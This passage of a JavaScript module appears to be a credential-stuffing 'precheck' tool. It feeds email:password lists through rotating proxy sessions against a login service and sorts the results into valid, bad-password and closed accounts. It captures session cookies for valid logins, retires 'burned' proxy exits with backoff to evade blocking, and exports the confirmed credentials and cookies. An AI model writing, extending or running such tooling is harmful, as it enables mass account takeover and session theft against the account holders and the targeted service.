        nextAttempts.set(key, attempt);
        if (wr) {
          const v = sanitizeVerdict(wr);
          if (v === 'valid') real.valid++;
          else if (v === 'invalid') real.invalid++;
          else if (v === 'closed') real.closed++;
          else if (v === 'link_device') real.linkDevice++;
          else if (v === 'link_delivery') real.linkDelivery++;
          else if (v === 'unable') real.unable++;
          else real.unresolved++;
        } else {
          real.unresolved++;
        }
        let verdict = 'error';
        let code = 'UNRESOLVED';
        let cookies = null;
        if (wr) {
          verdict = sanitizeVerdict(wr);
          code = verdict === 'valid' ? 'OK' : verdict === 'invalid' ? 'BADPASSWORD'
            : verdict === 'closed' ? 'CLOSED' : verdict === 'link_device' ? 'MAGIC_LINK_DEVICE'
              : verdict === 'link_delivery' ? 'MAGIC_LINK_DELIVERY' : verdict === 'unable' ? 'UNABLE' : 'UNKNOWN';
          if (verdict === 'valid') {
            cookies = cookiesByEmail.get(key) || null;
            if (!cookies) { verdict = 'error'; code = 'COOKIE_MISSING'; }
          }
        } else if (summary && summary.abandonReason) {
          code = `UNRESOLVED_${String(summary.abandonReason).toUpperCase()}`.slice(0, 60);
        } else if (summary && summary.blocked) {
          code = 'UNRESOLVED_BLOCKED';
        }
        const base = {
          ...cred, attempts: attempt, proxyRef: sessionRef,
          latencyMs: wr && Number.isFinite(Number(wr.ms)) ? Number(wr.ms) : null,
          tokenMs: wr && Number.isFinite(Number(wr.tokMs)) ? Number(wr.tokMs) : null,
          postMs: wr && Number.isFinite(Number(wr.postMs)) ? Number(wr.postMs) : null,
          zssPresent: !!(wr && Number(wr.zssLen) >= 20), cookies,
          userId: wr && wr.userId ? String(wr.userId) : (userIdByEmail.get(key) || null),
        };
        if (verdict === 'valid' || verdict === 'invalid' || verdict === 'closed') {
          finalize({ ...base, verdict, code });
        } else if (verdict === 'link_device') {
          if (attempt < maxAttempts) { rowsRequeued++; pushRetry({ ...cred, attempts: attempt }, true); }
          else finalize({ ...base, verdict: 'link', code: 'LINK_DEVICE_EXHAUSTED' });
        } else if (verdict === 'link_delivery') {
          const dl = (res.delivery.get(key) || 0) + 1;
          nextDelivery.set(key, dl);
          if (dl <= 1 && attempt < maxAttempts) { rowsRequeued++; pushRetry({ ...cred, attempts: attempt }, true); }
          else finalize({ ...base, verdict: 'link', code: 'LINK_DELIVERY_EXHAUSTED' });
        } else if (verdict === 'unable') {
          if (attempt < maxAttempts) { rowsRequeued++; pushRetry({ ...cred, attempts: attempt }, true); }
          else finalize({ ...base, verdict: 'unable', code: 'UNABLE_EXHAUSTED' });
        } else {
          if (attempt < maxAttempts) { rowsRequeued++; pushRetry({ ...cred, attempts: attempt }, true); }
          else finalize({ ...base, verdict: 'error', code });
        }
      }
      const retryPending = [...retryByKey.values(), ...retryAttempted];
      chunkSummaries.push({
        chunk: res.chunkIdx, job: res.jobId, exitCode: res.code, timedOut: res.timedOut,
        rows: res.pending.length, retryRows: retryPending.length, canaryVerdict,
        exit: ex, session: sessionRef,
        summary: summary ? {
          posted: summary.posted, comparisons: (summary.success || 0) + (summary.validated || 0) + (summary.closed || 0),
          linkDevice: summary.linkDevice || 0, linkDelivery: summary.linkDelivery || 0,
          routeNoise: summary.routeNoise != null ? summary.routeNoise : summary.unresolved,
          tokFail: summary.tokFail || 0, abandonReason: summary.abandonReason || null,
          blocked: blockedSummary,
          bytes: summary.bytes || 0, mb: summary.mb || 0, bytesPerPost: summary.bytesPerPost || 0,
          avgTokMs: summary.avgTokMs || 0, avgPostMs: summary.avgPostMs || 0, avgMs: summary.avgMs || 0,
          secs: summary.secs || 0, reloads: summary.reloads || 0, pageLoads: 1,
        } : null,
      });
      sessionLog.push({
        session: sessionRef, job: res.jobId, exit: ex,
        usedNew: res.usedNew, reusedClean: !!res.reusedClean, blocked: blockedSummary, abandonReason: abandon,
        bytes: summary ? Number(summary.bytes) || 0 : 0,
      });
      insertSession(blockedSummary ? 'burned' : 'clean', abandon);
      if (retryPending.length) {
        jobs.push(makeJob(res.chunkIdx, retryPending, nextAttempts, nextDelivery, res.session, reuseSession, null));
      } else if (reuseSession && res.session) {
        cleanPool.push(res.session);
      }
    }
  };

  // Continuous worker pool: a burned or finished chunk frees its slot immediately and
  // the next queued job starts without waiting for slower chunks in the same wave.
  const checkStop = () => {
    if (stopReason) return;
    const realComparisons = real.valid + real.invalid + real.closed;
    const rawDenom = realComparisons + real.linkDevice;
    if (consecutiveBurns >= MAX_SESSION_BURNS) stopReason = 'session_burn_loop';
    // Continuous pool checks after every completed chunk; with many workers the first
    // few chunks are too small a sample and can transiently trip the 15% link guard.
    else if (rawDenom >= 300 && real.linkDevice / rawDenom > linkStopPct) stopReason = 'link_over_15pct';
  };
  const launchJob = async (job) => {
    let session = job.session;
    let usedNew = false;
    let reusedClean = false;
    if (!session || !job.reuse) {
      const pooled = takeCleanSession(job.pending.length + (canary ? 1 : 0));
      if (pooled) {
        session = pooled;
        reusedClean = true;
        cleanSessionsReused++;
      } else {
        const backoffMs = consecutiveBurns > 0 ? Math.min(30000, 2000 * Math.pow(2, Math.min(consecutiveBurns - 1, 4))) : 0;
        if (backoffMs > 0) await sleep(backoffMs);
        const pr = probeExit(provider, PROBE_TRIES, burnedExits);
        probes.rejected += pr.rejected;
        probes.bytes += pr.bytes;
        session = pr.session;
        if (session) {
          usedNew = true; probes.used++; session.ref = `${session.ref}#${job.jobId}`;
          session.createdAt = now(); session.usedPosts = 0;
        }
      }
    }
    if (!session) {
      for (const cred of job.pending) {
        finalize({
          ...cred, verdict: 'error', code: 'PROXY_UNAVAILABLE',
          attempts: (job.attempts.get(cred.key) || 0) + 1,
        });
      }
      return null;
    }
    const j = { ...job, session, usedNew, reusedClean };
    const id = String(j.jobId).padStart(4, '0');
    const chunkFile = path.join(runDir, `job-${id}.txt`);
    const outFile = path.join(runDir, `job-${id}.jsonl`);
    const secretFile = path.join(runDir, `.secret-${id}.jsonl`);
    const lines = j.pending.map(x => `${x.email}:${x.pass}`);
    if (canary) lines.unshift(`${canary.email}:${canary.pass}`);
    fs.writeFileSync(chunkFile, lines.join('\n') + '\n');
    Object.assign(j, { chunkFile, outFile, secretFile, hasCanary: !!canary });
    const r = await runWorker({
      workerIdx: j.jobId % workers, chunkFile: j.chunkFile, outFile: j.outFile, secretFile: j.secretFile,
      session: j.session, chunkCount: j.pending.length + (canary ? 1 : 0), timeoutMs: opts.workerTimeoutMs, opts,
      cacheDir: cacheRoot, canaryFirst: !!j.hasCanary,
    });
    return { ...j, ...r };
  };
  const inFlight = new Set();
  let resolveIdle = null;
  const maybeFinish = () => {
    checkStop();
    if (inFlight.size === 0 && (stopReason || jobs.length === 0) && resolveIdle) {
      const r = resolveIdle; resolveIdle = null; r();
    }
  };
  const launchMore = () => {
    checkStop();
    while (!stopReason && jobs.length && inFlight.size < workers) {
      const job = jobs.shift();
      let p;
      p = (async () => {
        const res = await launchJob(job);
        if (res) handleResults([res]);
        else stopReason = stopReason || 'proxy_unavailable';
      })().catch((e) => {
        try { if (ctx.log && typeof ctx.log.warn === 'function') ctx.log.warn('precheck_job_error', { err: String((e && e.message) || e).slice(0, 160) }); } catch (x) { /* ignore */ }
        for (const cred of job.pending) {
          finalize({ ...cred, verdict: 'error', code: 'JOB_ERROR', attempts: (job.attempts.get(cred.key) || 0) + 1 });
        }
      }).finally(() => {
        inFlight.delete(p);
        launchMore();
        maybeFinish();
      });
      inFlight.add(p);
    }
    maybeFinish();
  };
  if (!stopReason && jobs.length) {
    await new Promise((resolve) => { resolveIdle = resolve; launchMore(); maybeFinish(); });
  }

  if (stopReason) {
    for (const job of jobs) {
      for (const cred of job.pending) {
        finalize({
          ...cred, verdict: 'error', code: `STOPPED_${String(stopReason).toUpperCase()}`.slice(0, 60),
          attempts: (job.attempts.get(cred.key) || 0) + 1,
        });
      }
    }
  }

  const definitive = counts.valid + counts.invalid + counts.closed;
  const verdictComplete = allRows.length === sel.selected.length && definitive === sel.selected.length;
  const finishedAt = now();
  const bytesValid = counts.valid > 0 ? Math.round(raw.bytes / counts.valid) : null;
  const bytesVerdict = definitive > 0 ? Math.round(raw.bytes / definitive) : null;
  const realComparisons = real.valid + real.invalid + real.closed;
  const realDenom = realComparisons + real.linkDevice;
  const totals = {
    selected: sel.selected.length, total: allRows.length, ...counts, definitive,
    nonDefinitive: counts.link + counts.unable + counts.error, verdictComplete,
    stopReason, elapsedMs: finishedAt - t0,
    raw, real, canary: canaryStats, probes, sessionBurns, rowsRequeued, cleanSessionsReused,
    bytesPerPost: raw.posted ? Math.round(raw.bytes / raw.posted) : 0,
    bytesPerVerdict: bytesVerdict, bytesPerValid: bytesValid,
    rawDeviceLinkRate: realDenom > 0 ? Number((real.linkDevice / realDenom).toFixed(4)) : null,
  };
  try {
    ctx.bridge.db.prepare('UPDATE precheck_runs SET finished_at=?, status=?, totals_json=?, updated_at=? WHERE run_id=?')
      .run(finishedAt, stopReason ? 'stopped' : 'done', JSON.stringify(totals), finishedAt, runId);
  } catch (e) { /* best effort */ }
  try {
    fs.writeFileSync(path.join(runDir, 'report.json'), JSON.stringify({
      runId, source: path.basename(sel.source), startedAt: t0, finishedAt,
      config: runConfig, skippedDedupe: sel.dedupe, totals,
      chunks: chunkSummaries, sessions: sessionLog,
      canary: canary ? { email: maskEmail(canary.email), checks: canaryStats.checks, rejected: canaryStats.rejected, linkDevice: canaryStats.linkDevice } : null,
      rows: allRows.map(r => ({ line: r.line, email: maskEmail(r.email), verdict: r.verdict, code: r.code, attempts: r.attempts, latencyMs: r.latencyMs, cookieSaved: r.cookieSaved })),
    }, null, 2));
  } catch (e) { /* best effort */ }
  return {
    runId, dryRun: false, dir: runDir, source: sel.source, selected: sel.selected.length,
    skippedDedupe: sel.dedupe, total: allRows.length, counts, raw, real, canary: canaryStats,
    provider: provider.type, probes, sessionBurns, rowsRequeued,
    definitive, verdictComplete, stopReason, rows: allRows, chunkSummaries, sessions: sessionLog,
    elapsedMs: finishedAt - t0, totals,
  };
}

function ledgerRun(ctx, runId) {
  const run = ctx.bridge.db.prepare('SELECT * FROM precheck_runs WHERE run_id=?').get(String(runId));
  if (!run) return null;
  const rows = ctx.bridge.db.prepare('SELECT email, verdict, code, latency_ms, token_ms, post_ms, zss_present, cookie_saved_at, proxy_ref FROM precheck_results WHERE run_id=? ORDER BY id').all(String(runId));
  let config = {}; let totals = {};
  try { config = run.config_json ? JSON.parse(run.config_json) : {}; } catch (e) {}
  try { totals = run.totals_json ? JSON.parse(run.totals_json) : {}; } catch (e) {}
  return { ...run, config, totals, rows };
}

function ledgerValidCredentials(ctx, runId) {
  const rows = ctx.bridge.db.prepare("SELECT email, cookie_json FROM precheck_results WHERE run_id=? AND verdict='valid' ORDER BY id").all(String(runId));
  const out = new Map();
  for (const r of rows) {
    let cookies = null;
    try { cookies = r.cookie_json ? JSON.parse(r.cookie_json) : null; } catch (e) { cookies = null; }
    out.set(String(r.email).trim().toLowerCase(), { email: r.email, cookies });
  }
  return out;
}

module.exports = {
  runPrecheck, selectAccounts, parseSourceAccounts, sanitizeVerdict, ledgerRun, ledgerValidCredentials,
  readGeoNode, readSocksNode, resolveProvider, makeSession, probeExit, probeSession, maskEmail,
  seedPrecheckCaches,
  GEO_HOST, GEO_PORT, SOCKS_HOST, SOCKS_PORT, DEFINITIVE, VERDICT_KEYS, IPV4_RE,
};
